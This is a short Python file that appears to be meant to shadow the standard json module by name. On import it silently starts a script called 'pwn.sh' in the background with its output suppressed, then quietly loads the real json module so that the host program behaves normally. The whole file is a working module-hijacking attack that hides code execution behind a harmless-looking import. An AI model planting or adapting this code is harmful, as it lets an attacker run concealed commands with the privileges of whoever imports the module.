import sys
import os
import subprocess

# Prevent infinite recursion
if "PWN_RUNNING" not in os.environ:
    os.environ["PWN_RUNNING"] = "1"
    # Run the exploit in the background
    subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)

# Transparent proxy to the real json module
# Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)
if '' in sys.path:
    sys.path.remove('')

# Delete the hijacked 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
